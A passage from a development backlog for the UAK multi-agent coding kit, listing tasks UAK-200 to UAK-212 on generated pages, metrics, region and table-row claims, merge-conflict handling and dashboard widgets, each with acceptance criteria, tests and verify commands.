(the wizard of UAK-159 and UAK-192, the dashboard of UAK-162, UAK-165 and UAK-198) and each has alt text that says what it shows, the existing cases that read the README (`test_tutorial_video`, `test_external_skills`, `test_tokens_elsewhere`, `test_setup_prepare`, `test_merge_engine_policy`, `test_ci_tiers`, `test_ci_shards`, `test_hook_session_start_speed`) keep passing unchanged: what they assert stays in the README or the task stops and lists the lines for the human's `uak allow`, the draft is shown to the human before review, as a rendered page and as plain text, in Spanish summary of each section's purpose; the README itself stays in English
- **Tests:** readme_is_at_most_150_lines, first_screen_answers_the_four_questions, no_selling_words, every_number_has_a_source, every_command_exists, llms_txt_agrees_with_the_readme, every_old_section_has_a_home
- **Verify:** `python3 kit/.uak/tests/test_readme.py && python3 scripts/kit_lint.py`
- **Next step:** read today's README once to list what it claims, then close it; write for a reader who has ten minutes and no context; the measurements are in `uak metrics`, kit/.uak/docs/WHY.md and docs/plans; the release (UAK v6.9) uses this README, so this task lands before it
## UAK-200 · The two pages are assembled from parts, so two tasks can work on a page at once

- **Type:** refactor
- **Priority:** P0
- **Estimate:** 10 h
- **Depends on:** UAK-198, UAK-196
- **Paths:** pages/, scripts/gen_pages.py, scripts/kit_lint.py, kit/.uak/bin/lib/dash.html, kit/.uak/bin/lib/setup.html, kit/.uak/tests/test_pages_assembled.py, kit/.uak/tests/timings/test_pages_assembled.txt, kit/.uak/tests/test_setup_design.py, .uak/PROJECT.md, AGENTS.md, kit/.uak/docs/WHY.md, docs/design/DIRECTION.md
- **Acceptance:** `kit/.uak/bin/lib/dash.html` and `kit/.uak/bin/lib/setup.html` are generated by `python3 scripts/gen_pages.py` from parts in `pages/` (not installed in a project): one folder per page with its markup, its styles and its script split by area (for the dashboard: shell and header, summary and its blocks, board, agents, messages, black box, memory, tokens, share, drawer, arrange, the pure logic; for the wizard: shell and rail, each screen, the run buttons, the pure logic), and one shared folder for what both pages carry (the design tokens and components between `uak-system:begin` and `uak-system:end`, the appearance control, the listbox). Why: from 2026-11-23 to 25 the tasks of plan "visual setup" could only run one at a time per page, because the protocol refuses two live claims on one path and every task listed `dash.html` or `setup.html`; `uak metrics` shows 28 tasks integrated on 2026-11-21 and 8 a day on the 24th and 25th, the generated pages are byte for byte the pages of today: the first commit of this task splits and regenerates with no change in the output (a case compares the generated files with the ones on main at the task's base); the product is unchanged: each page is still one file opened from `file://` or served by the wizard, with no build step for whoever installs or uses the kit, the shared block exists once: both pages get it from the same part, so "byte-identical in both pages" is true by construction; the case of `test_setup_design` that compares the two `:root` blocks keeps passing unchanged, `python3 scripts/gen_pages.py --check` fails when a generated page differs from what the parts give, naming the part; the kit's lint runs it; a hand edit of a generated page is refused with the sentence that says which part to edit. `Generated: kit/.uak/bin/lib/dash.html = python3 scripts/gen_pages.py` and the same for `setup.html` are in `.uak/PROJECT.md`, so a task that edits parts does not list the generated page in its Paths and the gate regenerates it on the merged result, as it does for `known-files.txt`, two tasks that edit different parts of the same page can be claimed at once and merge without a conflict in the generated page: a case makes two branches that change two parts, merges both and regenerates, a part is small enough to review: no part over 600 lines; the order of assembly is a list in one file, readable, and the page's weight bound is still measured on the generated file, AGENTS.md says in two sentences where a page's code lives and that a task lists parts, never the generated page; the open tasks of the plan (UAK-163, 164, 166, 167) get their Paths amended to parts in a file written with this task, for the human to publish
- **Tests:** generated_pages_equal_the_pages_of_today, check_names_the_part_that_differs, hand_edit_of_a_generated_page_is_refused, shared_block_comes_from_one_part, two_tasks_on_one_page_merge, no_part_over_600_lines, parts_are_not_installed
- **Verify:** `python3 kit/.uak/tests/test_pages_assembled.py && python3 kit/.uak/tests/test_setup_design.py && python3 scripts/gen_pages.py --check && python3 scripts/kit_lint.py`
- **Next step:** `scripts/gen_registry.py` and `scripts/gen_harness.py` are the kit's two generators with a `--check` the lint runs: follow their shape; `Generated:` in `.uak/PROJECT.md` (line 40) and its rule in kit/.uak/docs/WHY.md; `.uak/PROJECT.md` is the human's file, so the merge goes to the human. Do it when no task holds either page: it depends on the last tasks of v6.9 that touch them

## UAK-201 · The kit shows whether it is getting faster, and a lesson reaches the next agent without being asked for

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** UAK-197
- **Paths:** kit/.uak/bin/metrics, kit/.uak/bin/lib/metrics.py, kit/.uak/bin/lib/memory.sh, kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/bin/wt, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, kit/.uak/tests/test_metrics.py, kit/.uak/tests/test_lessons_loop.py, kit/.uak/tests/timings/test_metrics.txt, kit/.uak/tests/timings/test_lessons_loop.txt
- **Acceptance:** `uak metrics --trend` prints, per week and for the last seven days against the seven before: tasks integrated, the share rejected at least once, review rounds per task, the median from claim to INTEGRATED, the share that needed a human at merge, and how many times each lesson was shown; each line says the number of tasks behind it, and a week with fewer than five tasks says so instead of a percentage. Why: on 2026-11-25 the human asked whether the work was getting faster with the lessons recorded; `uak metrics` gave totals over 158 tasks (36 % rejected at least once, 1.61 rounds per task) and the per-day count had to be read by eye (28 on the 21st, 8 on the 25th); nothing said whether a lesson changed anything, a reject carries its cause: `uak review --verdict reject` takes `--cause` from a short fixed list (failure path not handled, test does not test, timing, process left, protocol, wording false, security, other) and refuses a reject without one; `uak metrics --trend` shows the causes per week, so "the same cause again" is visible. The list is in one place and CLI.md prints it, a lesson reaches the agent that needs it without being asked for: `uak claim` and `wt new` print the lessons tied to the task's Paths (the three most recent per path, in 300 characters each, as `uak next` shows them), and the record of the claim says which lessons were shown; today lessons are shown only by `uak next`, which the ledger counts 9 calls of in 158 tasks, a reject offers its lesson: after a reject the engine prints the one command that records it (`uak learn "…" --path … --task ID`) with the task's Paths filled in; `--learn "TEXT"` on the same `review` command records it in one step. Nothing is recorded without the reviewer writing the sentence, the loop can be judged: for each lesson, `uak metrics --trend` says how many tasks saw it and how many of those were later rejected with the lesson's cause, next to the same number for tasks before the lesson existed; with fewer than five tasks on a side it says "too few to tell", no foreground process is added to a session start, `claim` and `wt new` take no more than 300 ms longer with ten lessons on the task's paths, and a project with no lessons prints nothing
- **Tests:** trend_compares_two_weeks, a_week_with_few_tasks_says_so, reject_needs_a_cause, causes_are_counted_per_week, claim_shows_the_lessons_of_its_paths, reject_offers_its_lesson, lesson_effect_is_counted_or_too_few, claim_is_not_slower
- **Verify:** `python3 kit/.uak/tests/test_metrics.py && python3 kit/.uak/tests/test_lessons_loop.py`
- **Next step:** `kit/.uak/bin/metrics` and `kit/.uak/bin/lib/metrics.py` (the ledger it reads); `learn_mutate` and `recall_run` in kit/.uak/bin/lib/memory.sh; where `uak next` prints lessons in kit/.uak/bin/lib/status.sh (read it, do not edit it); the gate's library `review-merge.sh` is the human's file, so the merge goes to the human
## UAK-203 · A conflict in a generated file is resolved by regenerating it, at `done` and at the merge

- **Type:** fix
- **Priority:** P0
- **Estimate:** 5 h
- **Depends on:** UAK-201
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/docs/WHY.md, kit/.uak/docs/CLI.md, kit/.uak/tests/test_generated_conflict.py, kit/.uak/tests/timings/test_generated_conflict.txt
- **Acceptance:** when the only conflicts between a task's branch and the base are in files declared `Generated: PATH = COMMAND` in the base's `PROJECT.md`, `uak merge` does not send the task to the human: in its own clone it merges, takes either side of each generated file, runs COMMAND, checks the result as it already does for a generated file (COMMAND succeeds, the file equals what COMMAND writes, no other tracked file changed), runs the smoke and Verify on that result, and lands it; the record says which files were regenerated. Why: on 2026-11-24 and 25 an approved task lost a whole round (a new push, 30 to 60 minutes of CI, a new `done`, a new review) every time another task merged first, because both had regenerated `kit/.uak/settings/known-files.txt` and Git cannot merge it; it happened to UAK-162, UAK-192, UAK-194, UAK-195, UAK-165 and UAK-160, and the gate answered "Conflict with current base; a human must resolve and request a new review" for a file a command rewrites, the approval still holds for what was reviewed: the gate lands the reviewed tip merged with the base, and the only content that differs from "reviewed tip plus base" is inside generated files; a conflict in any other file is refused as today, and so is a generated file whose COMMAND fails or touches another file, `uak done` stops warning "UPSTREAM … you both edit it … Fix now, not at merge" for a file that is generated: it says the gate will regenerate it; for every other file the warning stays, the pull request on the forge may still show "conflicting" for that file: `uak merge` says so in one sentence, and when the task goes to the human for another reason the hint gives the three commands that resolve it (merge the base, run COMMAND, commit), nothing changes for a project with no `Generated:` line
- **Tests:** generated_conflict_is_regenerated_at_merge, other_conflict_is_still_refused, failing_generator_is_refused, done_does_not_warn_for_a_generated_file, record_names_the_regenerated_files, project_without_generated_is_unchanged
- **Verify:** `python3 kit/.uak/tests/test_generated_conflict.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** where the gate merges the base and where it runs the `Generated:` command (search `Generated` in kit/.uak/bin/lib/review-merge.sh; its rule is a row of kit/.uak/docs/WHY.md); the `UPSTREAM` warning in kit/.uak/bin/lib/done.sh; the gate's library is the human's file, so the merge goes to the human

## UAK-204 · Two tasks can work in the same file when they claim different regions of it

- **Type:** feature
- **Priority:** P0
- **Estimate:** 12 h
- **Depends on:** UAK-203
- **Paths:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/lint.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/commands.tsv, kit/AGENTS.md, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_region_claims.py, kit/.uak/tests/timings/test_region_claims.txt
- **Acceptance:** a task's `Paths` may name regions of a file: `PATH#NAME` (a function, a class or a method `Class.method`), several separated by commas (`setup.py#run_action,#TreeWatch`), or a marked block `PATH#block:NAME` between the comments `uak-region:begin NAME` and `uak-region:end NAME`; a bare `PATH` still means the whole file. Two live claims may share a file when their regions do not overlap; a whole-file claim overlaps every region of that file. Why: the human, 2026-11-26: "this kit is for building fast"; on 2026-11-24 and 25 tasks waited in a queue for a file another task held although they touched different functions (UAK-196 waited for UAK-160 for a day over `setup.py`), and Git itself merges two branches that edit different parts of a file. Regions are names, never line numbers: a line number stops being true at the first commit above it, regions are found by the kit, not trusted: `regions.py` gives the start and end line of each named region in a version of a file for Python (functions, classes, methods), shell (functions), JavaScript (top-level functions and `name = function`/arrow assignments) and marked blocks in any text file; a region that does not exist in the base is refused at `plan` with the names that do exist, and a file type with no parser accepts only marked blocks or the whole file, the claim is enforced where a path is enforced today: `uak done` and the gate refuse a change outside the task's regions, naming the hunk and the region it fell in or "outside every region" (new top-level code goes in a region the task declares as new with `PATH#new:NAME`, which no other live claim may also declare); deleting or renaming a region another live claim holds is refused, a refused claim says who holds what: "UAK-204 overlaps UAK-160 (kit-a1) on setup.py#run_action", and `uak wait ID --for free PATH#NAME` returns when it is released; the holder gets one message, the gate lands two such tasks one after the other without a human when Git merges them cleanly and the smoke and Verify pass on the merged result; a real textual conflict, or a red smoke, goes as today. The kit says plainly what regions do not protect against: two regions that depend on each other's behaviour; the smoke of the merged result is the check, and WHY.md says so, `uak status` and the dashboard's data show the regions of each live claim; `uak next` offers a task whose regions are free even when its file is held, nothing changes for a plan that uses bare paths; a kit older than this one reading a newer plan refuses a `#` path with a sentence that names the version needed
- **Tests:** regions_are_found_in_python_shell_and_js, a_marked_block_is_a_region, disjoint_regions_can_be_claimed_together, whole_file_overlaps_every_region, a_missing_region_is_refused_at_plan, change_outside_the_region_is_refused, new_code_needs_a_declared_new_region, refusal_names_the_holder_and_the_region, two_region_tasks_merge_without_a_human, bare_paths_behave_as_before
- **Verify:** `python3 kit/.uak/tests/test_region_claims.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** how `Paths` are parsed and compared for overlap (search `overlaps` in kit/.uak/bin/lib/claim.sh and kit/.uak/bin/lib/plan.sh) and how `done` and the gate decide "outside Paths" (search `SCOPE` in kit/.uak/bin/lib/done.sh and kit/.uak/bin/lib/review-merge.sh); the parser is a new Python file with no dependency (the standard `ast` for Python, a small scanner for shell and JavaScript); the gate's library is the human's file, so the merge goes to the human
## UAK-205 · The test of the generated pages finds the split commit by its hash, and says so when the history is not there

- **Type:** fix
- **Priority:** P0
- **Estimate:** 1 h
- **Depends on:** UAK-200
- **Paths:** kit/.uak/tests/test_pages_assembled.py, kit/.uak/tests/timings/test_pages_assembled.txt
- **Acceptance:** the case `generated_pages_equal_the_pages_of_today` names the commit of the split by its full hash, written in the test next to `BASE`, instead of asking `git log --diff-filter=A -- pages/PAGE/ORDER` which commit added the file. Why: on 2026-11-28 the first pull request that changed a part of a page (UAK-164, run 46193585932) failed this case on `windows (2)` in both attempts and passed on Linux and macOS: the Windows jobs check out with a depth of one commit, where the only commit is the pull request's merge commit, so the log named that commit as the one that added `ORDER`, and the case compared the branch's changed parts with the page of main before the split. Every task that edits a part would fail the same way, when the commit of the split or the base is not in the repository (a checkout with no history), the case does not compare anything it cannot read: it prints one line that says the history is not there and which commit it needed, and it is reported as a case that did not run, the way the kit reports one (UAK-195), never as a pass of the comparison; with the history present the comparison is the one of today, byte for byte, and a wrong hash fails the case, the other cases of the file do not change, and the workflow is not changed: Linux and macOS, which check out the whole history, keep running the comparison on every pull request
- **Tests:** split_commit_is_named_by_hash, shallow_checkout_says_the_history_is_missing, wrong_hash_fails
- **Verify:** `python3 kit/.uak/tests/test_pages_assembled.py`
- **Next step:** `first_parts` in kit/.uak/tests/test_pages_assembled.py (the `git log --diff-filter=A` call); a shallow clone for the new case is `git clone --depth 1 file://…` of the repository in a temporary folder; how a case reports that it did not run: search `did not run` in kit/.uak/tests
## UAK-206 · `plan --check` says which files a task will need and does not name, and when a task is too wide

- **Type:** feature
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-204
- **Paths:** kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_plan_check.py, kit/.uak/tests/timings/test_plan_check.txt
- **Acceptance:** `uak plan FILE --check` (and the publish, as a warning that does not stop it) prints, per task, the files the task's own text points at and its Paths do not hold: a kit command named in the Acceptance or the Tests (`uak wait`, `uak status`…) whose implementing file, as `kit/.uak/bin/lib/commands.tsv` gives it, is not in Paths; and a file of the repository written in backticks in the Acceptance that is not in Paths. A file named only in `Next step`, or after "read", is not reported. Each line names the task, the file and the words that point at it. Why: on 2026-11-28 two tasks stopped before any code because their plans left out the files their own criteria named (UAK-201: the option parser and the reviewer files; UAK-204: `wait.sh`, `status.sh` and the parser), and over 162 tasks, 36 of the 65 amends that could be compared added Paths; tasks amended after the claim were rejected 65 % of the time against 32 % for the rest, a task with more than four Paths that are not tests, timings or documents gets one line that says so and gives the number. Why: over the same 162 tasks, those with 1 to 4 Paths were rejected 27 % of the time and those with 5 to 8, 54 %, both are warnings with the word `WARN`: the check still ends `OK plan --check` when nothing else is wrong, a plan with no such case prints nothing new, and the check does not take more than 300 ms longer on a plan of twenty tasks
- **Tests:** a_command_named_without_its_file_is_reported, a_file_named_in_acceptance_is_reported, next_step_and_read_are_not_reported, a_wide_task_is_reported, a_clean_plan_prints_nothing_new, warnings_do_not_stop_the_publish
- **Verify:** `python3 kit/.uak/tests/test_plan_check.py`
- **Next step:** `plan_check_run` in kit/.uak/bin/lib/plan.sh; the third column of kit/.uak/bin/lib/commands.tsv gives the file of each command (read it, do not edit it); how a task's fields are read: `task_field` in kit/.uak/bin/lib/backlog.sh (read it)

## UAK-208 · The ledger records what a study of the kit needs: time blocked by a claim, and what CI said when the verdict was given

- **Type:** feature
- **Priority:** P1
- **Estimate:** 5 h
- **Depends on:** UAK-206
- **Paths:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/metrics, kit/.uak/bin/lib/metrics.py, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_metrics.py, kit/.uak/tests/timings/test_metrics.txt
- **Acceptance:** a refused claim leaves a record: which task was refused, which task held what (file or region), and when; `uak metrics --trend` gives, per week, the hours tasks waited for another task's claim (from the first refusal to the claim that succeeded) and the three files or regions most waited for. Why: on 2026-11-28 a reading of the whole ledger (162 tasks, 516 claim-hours) could not say how long tasks waited for a file another task held, which is the number that says whether region claims (UAK-204) made the work faster, a verdict records what the forge's checks said for the reviewed commit at that moment: `green`, `red`, `running` or `unknown` (no forge, no network, or the call took more than 5 s; the review is never delayed or refused for it); `uak metrics --trend` gives, per week, how many rejects were given on a green commit. Why: the same reading found that 41 of 57 rejects that named a real defect were on a commit whose checks are green today, but the checks were read weeks later, not when the reviewer looked, the claims that showed lessons and the cause of each reject are already recorded (UAK-201); `uak metrics --trend --json` gives every number of the trend as data, with the count of tasks behind each, so that a study does not parse sentences, nothing changes for a project with no forge; a claim that succeeds at once writes nothing new; `claim` is not slower by more than 100 ms
- **Tests:** a_refused_claim_is_recorded, waiting_hours_are_counted_per_week, verdict_records_the_checks, no_forge_records_unknown, a_slow_forge_does_not_delay_the_review, trend_is_given_as_data
- **Verify:** `python3 kit/.uak/tests/test_metrics.py`
- **Next step:** `check_collisions` in kit/.uak/bin/lib/claim.sh (where a claim is refused); `review_mutate` in kit/.uak/bin/lib/review-merge.sh and `rm_ci_checks` in the same file (how the gate already asks the forge); the trend in kit/.uak/bin/lib/metrics.py; the gate's library is the human's file, so the merge goes to the human

## UAK-207 · A task declares what it reads, and the kit says when that changed under it

- **Type:** feature
- **Priority:** P0
- **Estimate:** 12 h
- **Depends on:** UAK-208
- **Paths:** kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/backlog.sh, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/hints.sh, kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/lint.sh, kit/AGENTS.md, kit/.claude/commands/uak-plan.md, kit/.agents/skills/uak-plan/SKILL.md, kit/.gemini/commands/uak-plan.toml, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_read_footprint.py, kit/.uak/tests/timings/test_read_footprint.txt
- **Acceptance:** a task may carry `Reads:` next to `Paths:`: files or regions (`PATH#NAME`, as UAK-204 names them) the task depends on and does not change. `Reads` never blocks a claim and never overlaps anything: two tasks may read what a third writes. A region that does not exist in the base is refused at `plan` as a `Paths` region is. Why: regions (UAK-204) check what a task writes; WHY.md says they do not protect two regions that depend on each other's behaviour, and the published work nearest to this validates what was read only per file (STORM, 2026). A task that calls a function another task changed while it worked finds out at the merged smoke, after review, or not at all, `uak done` compares each region the task reads between the base when the task was claimed and the base now: for one that changed it prints one line, `READ-CHANGED PATH#NAME by UAK-NNN (owner)`, with the command that shows the change, and the record of the hand-in lists them; the hand-in is not refused. `uak status --task ID` shows the same at any time, the gate does the comparison again between the base the review saw and the base it lands on: when a read region changed after the approval, the record of the merge says `Reads-Changed:` with the regions, the gate runs the smoke and Verify on the merged result as it always does, and the reviewer and the author get one message each; the merge is not refused for it. The kit says plainly, in WHY.md, that this is a check of what was declared: a dependency nobody declared is still found only by the smoke, `uak done` proposes what was not declared: for a hand-in whose diff, inside the task's own regions, names a function or class of the repository outside the task's Paths and Reads (found by name with the parser of UAK-204, in Python, shell and JavaScript), it prints up to five lines `READS? PATH#NAME` as a suggestion for the next plan; it never changes the task, the plan command of each coding tool tells the planner to write `Reads` for what a task calls and does not own (the Claude Code file is the source; the others are regenerated with `python3 scripts/gen_harness.py`); `uak lint` accepts the field, nothing changes for a task with no `Reads`; `done` is not slower by more than 300 ms for a task that reads ten regions; a kit older than this one ignores the field
- **Tests:** reads_never_block_a_claim, a_missing_read_region_is_refused_at_plan, done_reports_a_read_region_that_changed, done_names_who_changed_it, the_gate_records_reads_changed_after_approval, the_merge_is_not_refused, undeclared_reads_are_suggested, a_task_without_reads_is_unchanged
- **Verify:** `python3 kit/.uak/tests/test_read_footprint.py && python3 kit/.uak/tests/test_region_claims.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** how `Paths` are read and normalised (`task_field`, `normalize_paths` in kit/.uak/bin/lib/backlog.sh) and how a region's text is found in a version of a file (kit/.uak/bin/lib/regions.py); `done_region_check` in kit/.uak/bin/lib/done.sh and `rm_region_check` in kit/.uak/bin/lib/review-merge.sh; the base of the claim is in the task's record; the gate's library is the human's file, so the merge goes to the human
## UAK-209 · A row of a Markdown table is a region a task can claim

- **Type:** feature
- **Priority:** P0
- **Estimate:** 6 h
- **Depends on:** UAK-207
- **Paths:** kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/backlog.sh, kit/AGENTS.md, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_region_claims.py, kit/.uak/tests/timings/test_region_claims.txt
- **Acceptance:** a task's `Paths` may name rows of a Markdown table: `PATH#row:KEY` is every row of the file's tables whose first cell, with its backticks and leading spaces removed, begins with KEY as a whole word (`CLI.md#row:claim` is the rows of `claim` in both tables); `PATH#new:row:KEY` is rows the task adds under a KEY no row has in the base, which no other live claim may also declare. KEY has no space and no comma; a header row and its separator belong to no task. Why: the human, 2026-11-28: "why are we not using the new function so that two agents touch the same files; we could start trying it with the pending tasks". They cannot: UAK-163, UAK-167 and UAK-207 each hold `CLI.md` whole, almost every task of the kit adds a row to `CLI.md` or `WHY.md`, and the only region a Markdown file accepts today is a block between comments, which ends a table when it is put between two rows (checked on 2026-11-28 with the forge's own renderer: the rows after the comment are shown as plain text), rows are found by the kit, as functions are: `regions.py list` gives each KEY with its lines; a `row:KEY` that matches no row in the base is refused at `plan` with the keys that exist; a file that is not Markdown refuses `row:`, the claim is enforced by the same invariant as every region (UAK-204): at `uak done` and at the gate, every line of the file the task does not hold is identical byte for byte, line endings included; a row the task changed, added or removed outside its keys is refused, naming the row's KEY and the task that holds it, if one does; adding a row with the KEY of another live claim is refused, two live claims may share the file when their keys differ; a whole-file claim and a `block:` that contains the rows overlap them; a refused claim names the holder and the row, and `uak wait ID --for free PATH#row:KEY` returns when it is released, nothing changes for a plan with no `row:`; a kit older than this one refuses the path with the sentence that names the version needed, as it does for any `#` path
- **Tests:** rows_are_found_in_a_markdown_table, a_row_key_is_a_whole_word, a_missing_row_is_refused_at_plan, disjoint_rows_can_be_claimed_together, a_change_to_another_row_is_refused, a_new_row_needs_a_declared_key, a_comment_between_rows_is_not_needed, plans_without_rows_behave_as_before
- **Verify:** `python3 kit/.uak/tests/test_region_claims.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** how a marked block is found and enforced in kit/.uak/bin/lib/regions.py (search `block:`; `parse_spec` and the function that compares what a task holds with what it changed); the comment that lists the kinds of region in kit/.uak/bin/lib/backlog.sh. Read kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/plan.sh, kit/.uak/bin/lib/done.sh and kit/.uak/bin/lib/wait.sh to confirm they pass a region's name to the parser without looking inside it; a file among them that must change is asked for with an amend before any code

## UAK-210 · The gate lands two tasks that changed different rows of the same table, also when Git calls it a conflict

- **Type:** feature
- **Priority:** P0
- **Estimate:** 8 h
- **Depends on:** UAK-209
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/regions.py, kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/hints.sh, kit/.uak/docs/CLI.md, kit/.uak/docs/WHY.md, kit/.uak/tests/test_row_merge.py, kit/.uak/tests/timings/test_row_merge.txt
- **Acceptance:** when the only conflicts between a task's branch and the base are in Markdown files where the task holds rows (`row:` or `new:row:`, UAK-209), `uak merge` does not send the task to the human: in its own clone it builds each such file from the base, replaces the rows the task holds with the task's rows as reviewed, and puts the rows the task adds after the last row of the same table in the base (after the row they followed in the task's branch, when that row is still there). Why: Git conflicts on two branches that change neighbouring lines or add a line in the same place, and a table's rows are neighbouring lines; two tasks that each add one row at the end of `WHY.md`, which is what almost every task of the kit does, conflict every time, and each conflict costs a new push, 30 to 60 minutes of CI, a new hand-in and a new review, as the generated files did before UAK-203, the result is proved, not trusted, before it lands: every line outside the task's rows is identical byte for byte to the base; every row the task holds is identical byte for byte to the reviewed tip; no row is lost and none appears twice; the smoke and Verify run on that result as on any merge; the record of the merge names the files resolved this way. When any of this does not hold, or a conflict touches a line that is not a row the task holds, the merge is refused as today, `uak done` stops warning "UPSTREAM … Fix now, not at merge" for a file where the task holds only rows and the other change is in other rows: it says the gate will join them; for every other case the warning stays, the pull request on the forge may still show "conflicting": `uak merge` says so in one sentence, and when the task goes to the human for another reason the hint gives the commands that resolve it (merge the base, keep both rows, commit), nothing changes for a task that holds no rows, and nothing changes for a file with no conflict
- **Tests:** two_tasks_adding_a_row_at_the_end_both_land, neighbouring_rows_changed_by_two_tasks_both_land, a_conflict_outside_the_held_rows_is_refused, the_landed_file_is_base_plus_the_held_rows, no_row_is_lost_or_doubled, done_does_not_warn_for_rows_the_gate_joins, the_record_names_the_joined_files, a_task_without_rows_is_unchanged
- **Verify:** `python3 kit/.uak/tests/test_row_merge.py && python3 kit/.uak/tests/test_generated_conflict.py && python3 kit/.uak/tests/test_region_claims.py && python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** how the gate resolves a conflict that is only in generated files (`rm_generated_conflict` in kit/.uak/bin/lib/review-merge.sh, UAK-203): this is the same shape with rows in place of a command; the rows of a version of a file come from kit/.uak/bin/lib/regions.py (UAK-209); the `UPSTREAM` warning in kit/.uak/bin/lib/done.sh; the gate's library is the human's file, so the merge goes to the human
## UAK-211 · A countdown to the delivery, with the pace the plan needs

- **Type:** feature
- **Priority:** P1
- **Estimate:** 6 h
- **Depends on:** UAK-166
- **Paths:** kit/.uak/bin/clock, kit/.uak/bin/lib/dash.py, pages/dash/js-20-countdown.js, pages/dash/ORDER, pages/dash/js-19-catalogue.js, pages/dash/css-widgets.css, pages/dash/js-01-prelude.js, kit/.uak/docs/CLI.md, docs/DASHBOARD.md, kit/.uak/tests/test_dashboard_countdown.py, kit/.uak/tests/timings/test_dashboard_countdown.txt
- **Acceptance:** `uak clock "START" "DEADLINE" --write` writes, next to `Freeze-Epoch`, the start and the deadline of the event (`Start-Epoch`, `Deadline-Epoch`) in `.uak/PROJECT.md`; without `--write` nothing changes; a project that has only `Freeze-Epoch` works as today. Why: the human, 2026-11-29: "something like a countdown to the delivery date would be incredible"; today `uak clock` writes only the freeze, so no page can know when the event ends, and the first build of UAK-166 read a field that no command wrote, the catalogue of UAK-166 gains the component Countdown, as the approved mock-up `docs/design/uak-166/b2.html` draws it, in the three sizes: days, hours, minutes and seconds to the deadline, counted by the page's own clock between two refreshes; two aligned bars, time gone and plan integrated, with the gap between them drawn; the freeze and the deadline marked on the way; in the last hour it shows minutes and seconds and changes state; after the freeze it says frozen, after the deadline it says so and stops, it says the pace in one sentence, from data the engine already records: how many tasks are left, one task every how many minutes is needed to finish before the freeze, one every how many minutes the team has done since the start, and where that pace ends against the deadline. With fewer than two integrated tasks it says there is not enough to tell, and gives no number, with no deadline set it takes one row and gives the command that sets it; outside Hackathon mode it is still offered when a deadline is set, every number has a test with a fixture and a fixed clock; screenshots of the three sizes, of the last hour and of the frozen state, at 1280 and 390, light and dark, in two palettes, are in `.uak-shots/UAK-211/` with the design critic's `VERDICT: SHIP` for the task's commit, and the human sees them before the review, the page is changed through its parts (one new part, added to `pages/dash/ORDER`), regenerated with `python3 scripts/gen_pages.py`; the generated page is not in the Paths
- **Tests:** clock_writes_the_start_and_the_deadline, clock_without_write_changes_nothing, countdown_counts_to_the_deadline, the_last_hour_changes_state, the_pace_needed_and_the_pace_done, too_few_integrations_give_no_pace, no_deadline_gives_the_command, countdown_has_three_sizes
- **Verify:** `python3 kit/.uak/tests/test_dashboard_countdown.py && python3 kit/.uak/tests/test_dashboard_layout.py`
- **Next step:** where `Freeze-Epoch` is written (kit/.uak/bin/clock) and read (`Freeze-Epoch` in kit/.uak/bin/lib/dash.py); how UAK-166 declares a component, its three sizes and its place in the catalogue (pages/dash/js-17-widgets.js, pages/dash/js-19-catalogue.js); the mock-up's countdown

## UAK-212 · Checks and Deployment: the dashboard shows whether the pull requests pass and whether the app answers

- **Type:** feature
- **Priority:** P2
- **Estimate:** 8 h
- **Depends on:** UAK-211
- **Paths:** kit/.uak/bin/lib/dash.py, pages/dash/js-21-live.js, pages/dash/ORDER, pages/dash/js-19-catalogue.js, pages/dash/css-widgets.css, pages/dash/js-01-prelude.js, kit/.uak/docs/SECURITY.md, docs/DASHBOARD.md, kit/.uak/tests/test_dashboard_live.py, kit/.uak/tests/timings/test_dashboard_live.txt
- **Acceptance:** Checks: the catalogue of UAK-166 gains the component the approved mock-up `docs/design/uak-166/b2.html` draws, in the three sizes: the open pull requests of the tasks against their checks, each cell passed, failed, running or not reported, the failing ones first with the name of the check. `dash.py` asks the forge once per refresh at most, and not more often than once a minute, with the forge's own tool and a limit of 5 s; a name of a check cannot change the result of another; with no forge, no tool, no network or no answer in time the component takes one row and says which. The page itself makes no request. Why: the first build of UAK-166 could show only the failures `pr-sync` had recorded, never a pass, and the human approved the matrix of the mock-up on 2026-11-29, Deployment: the component shows the `Live-URL`, when it last answered, with which code and in how long, and the curve of the last answers with the missed ones marked. The answers come from `dash.py --watch`, which asks the `Live-URL` of the base's `PROJECT.md` once per refresh at most and not more often than once a minute: only an `https` address, one request with no credentials and no cookie, no redirect followed, 3 s at most, the body not read; it keeps the last 24 answers in the directory it writes the page to, never in the claims. A run without `--watch` asks nothing and shows what is kept. With no `Live-URL` the component takes one row and says how to set it, what this asks and what it does not is written in 